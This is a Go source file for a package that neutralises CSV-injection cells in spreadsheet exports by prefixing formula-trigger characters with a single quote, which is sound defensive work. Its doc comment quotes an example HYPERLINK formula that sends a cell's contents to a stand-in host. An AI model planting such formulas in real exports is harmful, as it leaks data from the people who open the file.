// Package csvsafe neutralises the cells of a CSV file a person opens in a spreadsheet (OWASP CSV
// injection): a cell that starts with =, +, -, @, a tab or a carriage return is read as a formula by
// Excel, LibreOffice and Google Sheets, so a supplier or material name like
// =HYPERLINK("http://x/?"&A1,"open") would run when the accountant opens the export. Such a cell is
// prefixed with a single quote, which the spreadsheet shows as text. Every CSV export writes its text
// cells through [Cell] or [Row].
package csvsafe

// triggers are the first characters a spreadsheet reads as the start of a formula.
const triggers = "=+-@\t\r"

// Cell returns s, prefixed with a single quote when it starts with a formula trigger.
func Cell(s string) string {
	if s == "" {
		return s
	}
	for i := 0; i < len(triggers); i++ {
		if s[0] == triggers[i] {
			return "'" + s
		}
	}
	return s
}

// Row returns the cells of a row, each through [Cell].
func Row(cells ...string) []string {
	out := make([]string, len(cells))
	for i, c := range cells {
		out[i] = Cell(c)
	}
	return out
}
